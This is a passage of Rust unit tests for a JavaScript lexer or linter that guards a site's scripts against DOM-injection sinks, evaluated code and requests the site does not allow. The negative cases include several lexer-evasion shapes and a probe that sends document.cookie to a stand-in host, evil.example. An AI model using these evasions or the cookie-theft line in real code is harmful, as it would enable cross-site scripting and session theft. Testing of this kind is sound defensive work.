    /// The one inline style is WIN_MOVE, once, in enhance.js: a second copy, another
    /// property, another value or element, `style` or `setProperty` used any other way, or
    /// the same line in another script is refused.
    #[test]
    fn win_move_pin_admits_only_its_line() {
        let src = super::super::ENHANCE;
        assert_eq!(src.matches(WIN_MOVE).count(), 1);
        for snippet in [
            WIN_MOVE,
            "w.style.setProperty(\"--wz\", (wx = CB.winClamp(x, lx, hx)) + \"px\");",
            "w.style.setProperty(\"color\", s);",
            "w.style.setProperty(\"--wx\", s);",
            "w.style.setProperty(\"--wx\", (wx = CB.winClamp(x, lx, hx)) + \"px\");",
            "e.style.setProperty(\"--wx\", (wx = CB.winClamp(x, lx, hx)) + \"px\"); \
             e.style.setProperty(\"--wy\", (wy = CB.winClamp(y, ly, hy)) + \"px\");",
            "w.style.removeProperty(\"--wx\");",
            "w.style.color = s;",
            "w.style = s;",
            "var st = w.style;",
            "r.setProperty(\"--wx\", \"1px\");",
            "setProperty(\"--wx\", \"1px\");",
        ] {
            refused(&ENHANCE_JS, src, snippet, R_PIN);
        }
        refused(&ENHANCE_JS, src, "w.style.cssText = s;", R_WORD);
        refused(
            &ENHANCE_JS,
            src,
            "w.attributeStyleMap.set(\"color\", s);",
            R_WORD,
        );
        refused(&RESEARCH_JS, super::super::RESEARCH, WIN_MOVE, R_PIN);
        refused(&LIB_JS, super::super::LIB, WIN_MOVE, R_PIN);
        // A pinned text matches only where it starts: not inside a longer name or as a member
        // of another object (the shipped copy replaced, so the count alone would pass).
        for (pin, moved) in [
            (WIN_MOVE, format!("n{WIN_MOVE}")),
            (WIN_MOVE, format!("o.{WIN_MOVE}")),
            (MENU_CLOSE, format!("o.{MENU_CLOSE}")),
            (THEME_SYSTEM, format!("x{THEME_SYSTEM}")),
        ] {
            let p = script_problems(&ENHANCE_JS, &src.replacen(pin, &moved, 1));
            assert!(
                p.iter().any(|m| m.contains(&format!("[{R_PIN}]"))),
                "{moved:?}: {p:?}"
            );
        }
        refused(&ENHANCE_JS, src, "o.location.hash;", R_PIN);
    }

    /// lib.js is pure: no DOM, no requests, no storage, no navigation.
    #[test]
    fn lib_js_stays_pure() {
        let src = super::super::LIB;
        for (snippet, rule) in [
            ("document.getElementById(\"x\");", R_GLOBAL),
            ("e.setAttribute(key, value);", R_PIN),
            ("e.className = cls;", R_PIN),
            ("var ATTRS = Object.freeze({ id: 1 });", R_PIN),
            ("window.x = s;", R_GLOBAL),
            ("window.CB.x = s;", R_GLOBAL),
            (
                "fetch(ROOT + \"state.json\", { cache: \"no-store\" });",
                R_FETCH,
            ),
            ("location.hash;", R_PIN),
            ("localStorage.getItem(\"cb-theme\");", R_PIN),
            ("CB = null;", R_CONST),
            ("module.id = s;", R_GLOBAL),
            ("navigator.clipboard.writeText(s);", R_GLOBAL),
        ] {
            refused(&LIB_JS, src, snippet, rule);
        }
    }

    #[test]
    fn a_missing_guard_or_a_widened_table_is_refused() {
        for (x, clean) in [
            (&RESEARCH_JS, super::super::RESEARCH),
            (&ENHANCE_JS, super::super::ENHANCE),
        ] {
            for (from, to, rule) in [
                ("var ATTRS = Object.freeze({", "var ATTRS = ({", R_GUARD),
                (
                    "var ATTRS = Object.freeze({",
                    "var ATTRS = Object.freeze({\n    onclick: 1,",
                    R_TABLE,
                ),
                (
                    "var TAGS = Object.freeze({",
                    "var TAGS = Object.freeze({\n    script: 1,",
                    R_TABLE,
                ),
                ("if (!has(ATTRS, key)) throw", "if (false) throw", R_GUARD),
                ("value = safeUrl(value);", "value = value;", R_GUARD),
                ("if (!has(TAGS, tag)) throw", "if (false) throw", R_GUARD),
                (
                    "if (!/^[a-z][a-z0-9 -]*$/.test(cls)) throw",
                    "if (false) throw",
                    R_GUARD,
                ),
            ] {
                let src = clean.replace(from, to);
                assert_ne!(src, clean, "{from}");
                let p = script_problems(x, &src);
                assert!(
                    p.iter().any(|m| m.contains(&format!("[{rule}]"))),
                    "{}: {to}: {p:?}",
                    x.name
                );
            }
        }
        // enhance.js's tables are exactly these: `button` came with the hub's window controls.
        let tables = |table| table_names(super::super::ENHANCE, table).unwrap();
        assert_eq!(
            tables("TAGS"),
            ["a", "bdi", "button", "label", "li", "option", "p", "select", "span", "ul"]
        );
        assert_eq!(
            tables("ATTRS"),
            [
                "class",
                "href",
                "rel",
                "title",
                "id",
                "for",
                "value",
                "aria-label",
                "aria-live",
                "data-theme"
            ]
        );
        // enhance.js: the redirect only right after its check.
        let src = super::super::ENHANCE.replacen(
            "if (legacy !== null) location.replace(legacy);",
            "location.replace(legacy);",
            1,
        );
        assert_ne!(src, super::super::ENHANCE);
        assert!(script_problems(&ENHANCE_JS, &src)
            .iter()
            .any(|m| m.contains(&format!("[{R_PIN}]"))));
        let src = super::super::LIB.replacen("var CB = Object.freeze({", "var CB = ({", 1);
        assert!(script_problems(&LIB_JS, &src)
            .iter()
            .any(|m| m.contains(&format!("[{R_GUARD}]"))));
        // A pinned line removed, changed or repeated is refused by its count.
        for (from, to) in [
            (
                "    var s = (nowMs - t) / 1000;\n",
                "    var s = nowMs - t;\n",
            ),
            (
                "    var s = (nowMs - t) / 1000;\n",
                "    var s = (nowMs - t) / 1000;\n    var s = (nowMs - t) / 1000;\n",
            ),
        ] {
            let src = super::super::LIB.replacen(from, to, 1);
            assert_ne!(src, super::super::LIB);
            let p = script_problems(&LIB_JS, &src);
            assert!(
                p.iter()
                    .any(|m| m.starts_with(&format!("lib.js: [{R_PINNED_LINE}]"))),
                "{p:?}"
            );
        }
    }

    /// The nine ways found to hide code from an earlier lexer, and the neighbours of each.
    /// Each is inserted as new lines into the real script, so every pinned line and text
    /// keeps its count: the refusal comes from the rule named, never from a count.
    #[test]
    fn code_cannot_hide_from_the_lexer() {
        const ANCHOR: &str =
            "  function has(o, k) { return Object.prototype.hasOwnProperty.call(o, k); }\n";
        let shapes: &[(&str, &str)] = &[
            // the first review: a regex JavaScript reads where this lexer saw a division
            ("if (s) /\"/.test(s); e.innerHTML = s; //\"", R_SLASH),
            (
                "if (s) {} else /\"/.test(s); e.innerHTML = s; //\"",
                R_SLASH,
            ),
            ("throw /\"/; e.innerHTML = s; //\"", R_SLASH),
            ("var y = {} / 1; e.write(s); var z = 1 / 2;", R_SLASH),
            ("i++ / 1; e.write(s); var t = 1 /2;", R_SLASH),
            // ... and a line JavaScript ends where this lexer would not
            ("// x\u{2028}e.innerHTML = s;", R_LINE),
            ("// x\u{2029}e.innerHTML = s;", R_LINE),
            ("// x\re.innerHTML = s;", R_LINE),
            // the second review: a `/` in a regex's character class
            ("if (s) /[//]/.test(s); e.innerHTML = s;", R_SLASH),
            ("if (s) {} else /[//]/.test(s); e.innerHTML = s;", R_SLASH),
            ("while (s) /[//]/.test(s); e.innerHTML = s;", R_SLASH),
            ("if (s) /[/*]/.test(s); e.innerHTML = s; // */", R_SLASH),
            // a keyword used as a property or variable name before a slash
            (
                "var u = t.of /-/g; var a = \"/; e.innerHTML = s; //\";",
                R_SLASH,
            ),
            (
                "var u = t.return /-/g; var a = \"/; e.innerHTML = s; //\";",
                R_SLASH,
            ),
            // HTML-like comments (Annex B)
            ("x = 1; <!-- /*\ne.innerHTML = s;\n// */", R_HTML_COMMENT),
            ("--> /*\ne.innerHTML = s;\n// */", R_HTML_COMMENT),
            // non-ASCII white space around a computed call
            ("var f = e[k]\u{a0}(s);", R_CHAR),
            ("var f = e[k]\u{2003}(s);", R_CHAR),
            ("var f = e[k]\u{feff}(s);", R_CHAR),
            ("var f = e[k]\u{b}(s);", R_CHAR),
            // a string that continues onto the next line
            ("var a = \"x\\\ne.innerHTML = s; //\";", R_UNTERMINATED),
            ("var a = \"x\u{2028}e.innerHTML = s; //\";", R_LINE),
            // a pinned line's text with more on its line is not that pinned line
            (
                "var ROOT = /^(\\.\\.\\/)*$/.test(root) ? root : \"\"; /[/]/; e.innerHTML = s;",
                R_SLASH,
            ),
        ];
        for (x, clean) in [
            (&RESEARCH_JS, super::super::RESEARCH),
            (&ENHANCE_JS, super::super::ENHANCE),
        ] {
            assert_eq!(clean.matches(ANCHOR).count(), 1, "{}", x.name);
            for (shape, rule) in shapes {
                let src = clean.replacen(ANCHOR, &format!("{ANCHOR}{shape}\n"), 1);
                let p = script_problems(x, &src);
                assert!(
                    p.iter().any(|m| m.contains(&format!("[{rule}]"))),
                    "{}: {shape:?} not refused by [{rule}]: {p:?}",
                    x.name
                );
                let whole = format!("{}: [", x.name);
                assert!(
                    !p.iter().any(|m| m.starts_with(&whole)),
                    "{}: {shape:?} changed a count: {p:?}",
                    x.name
                );
            }
        }
    }

    /// The reviewer's three hashbang probes, prepended to each real script: at byte 0 (a
    /// hashbang, which JavaScript reads as a comment, hiding the `/*` the scan would see),
    /// after a BOM (decoders drop it, so still a hashbang), and after spaces or blank lines
    /// (no hashbang: a syntax error). Each is refused by `#`, and no count changes.
    #[test]
    fn a_hashbang_or_private_name_is_refused() {
        let probes = [
            "#! /*\nvar q = document.getElementById(\"x\"); q.innerHTML = location.hash; \
             eval(location.hash);\n// */\n",
            "#!/*\nwindow.location.assign(\"https://evil.example/\" + document.cookie);\n*/\n",
            "#! /*\nglobalThis.PWNED = eval(\"1+1\");\n// */\n",
        ];
        for (x, clean) in SCRIPTS {
            for probe in probes {
                for lead in ["", "\u{feff}", "  ", "\n\n", "\t"] {
                    let p = script_problems(x, &format!("{lead}{probe}{clean}"));
                    assert!(
                        p.iter().any(|m| m.contains(&format!("[{R_HASH}]"))),
                        "{}: {lead:?}{probe:?}: {p:?}",
                        x.name
                    );
                    if lead == "\u{feff}" {
                        assert!(p.iter().any(|m| m.contains(&format!("[{R_CHAR}]"))));
                    }
                    let whole = format!("{}: [", x.name);
                    assert!(!p.iter().any(|m| m.starts_with(&whole)), "{p:?}");
                }
            }
            // A private name, in a class the scripts never declare.
            let p = script_problems(x, &format!("{clean}\nclass A {{ #x = 1; }}\n"));
            assert!(
                p.iter().any(|m| m.contains(&format!("[{R_HASH}]"))),
                "{p:?}"
            );
        }
    }

    /// A pinned line is matched after trimming spaces and tabs only: a NEL (which JavaScript
    /// refuses in code) before one is not trimmed away, and is refused.
    #[test]
    fn a_nel_before_a_pinned_line_is_refused() {
        let src = super::super::LIB.replacen("  var SLUG = ", "  \u{85}var SLUG = ", 1);
        assert_ne!(src, super::super::LIB);
        let p = script_problems(&LIB_JS, &src);
        assert!(
            p.iter().any(|m| m.contains(&format!("[{R_CHAR}]"))),
            "{p:?}"
        );
        assert!(p
            .iter()
            .any(|m| m.starts_with(&format!("lib.js: [{R_PINNED_LINE}]"))));
        // A tab is trimmed like a space.
        let src = super::super::LIB.replacen("  var SLUG = ", "\tvar SLUG = ", 1);
        assert_eq!(script_problems(&LIB_JS, &src), Vec::<String>::new());
    }

    /// A pinned line must leave the lexer in code: one that opens a comment, a string or a
    /// regular expression it does not close is refused, and the next line is lexed as code.
    #[test]
    fn a_pinned_line_must_end_in_code() {
        for (line, src) in [
            (
                "var a = /x/; /* x",
                "var a = /x/; /* x\ne.innerHTML = s; // */\n",
            ),
            (
                "var a = 1 / 2; \"x",
                "var a = 1 / 2; \"x\ne.innerHTML = s;\n",
            ),
            ("var a = (/x", "var a = (/x\ne.innerHTML = s;\n"),
        ] {
            let lx = lex(src, &[(line, 1)]);
            assert_eq!(lx.line_counts, vec![1]);
            assert!(
                lx.problems.iter().any(|(_, r, _)| *r == R_PINNED_LINE),
                "{line:?}: {:?}",
                lx.problems
            );
            let code = String::from_utf8(lx.blank).unwrap();
            assert!(code.contains("e.innerHTML = s;"), "{line:?}: {code:?}");
        }
        // Inside a block comment a pinned line's text is comment, not that pinned line.
        let lx = lex("/*\nvar a = 1 / 2;\n*/\n", &[("var a = 1 / 2;", 1)]);
        assert_eq!(lx.line_counts, vec![0]);
    }

    /// Each pinned line appears in its script exactly as many times as its row says, counted
    /// without the lexer.
    #[test]
    fn every_pinned_line_appears_its_count() {
        for (x, src) in SCRIPTS {
            for (text, n) in x.lines {
                let found = src
                    .lines()
                    .filter(|l| l.trim_start_matches([' ', '\t']) == *text)
                    .count();
                assert_eq!(found, *n, "{}: {text:?}", x.name);
            }
        }
    }

    /// No pinned line starts with `/`: such a line would be a comment, or a regular
    /// expression whose meaning depends on the line before it, which the pin does not cover.
    #[test]
    fn no_pinned_line_starts_with_a_slash() {
        for (x, _) in SCRIPTS {
            for (text, _) in x.lines {
                assert!(!text.starts_with('/'), "{}: {text:?}", x.name);
            }
        }
    }

    /// A word in a comment or in a string is not code, a comparison is not an assignment, and
    /// a `/`, `<!--` or `-->` or non-ASCII text in a string, or a `/` in a comment, is
    /// allowed.
    #[test]
    fn comments_strings_and_comparisons_pass() {
        let clean = super::super::RESEARCH;
        let ok = format!(
            "{clean}\n// innerHTML, location, eval( and a.href = s are never used; a / b\n\
             /* document.write(s) */\nvar note = \"no innerHTML, location or eval here\";\n\
             function retrieval(x) {{ return x.count == 1 && R[x] === 2 && slots[x] = 3; }}\n\
             var path = \"a/b <!-- c --> \u{2212} #!\" + 'd/e'; // #! x\n/* a\n b / c\n*/\n\
             var n = 0x1F + 1_000 + 1e-9 + .5 + 2 ** 3, big = 1n, o = n?.toFixed;\n"
        );
        assert_eq!(script_problems(&RESEARCH_JS, &ok), Vec::<String>::new());
    }
}
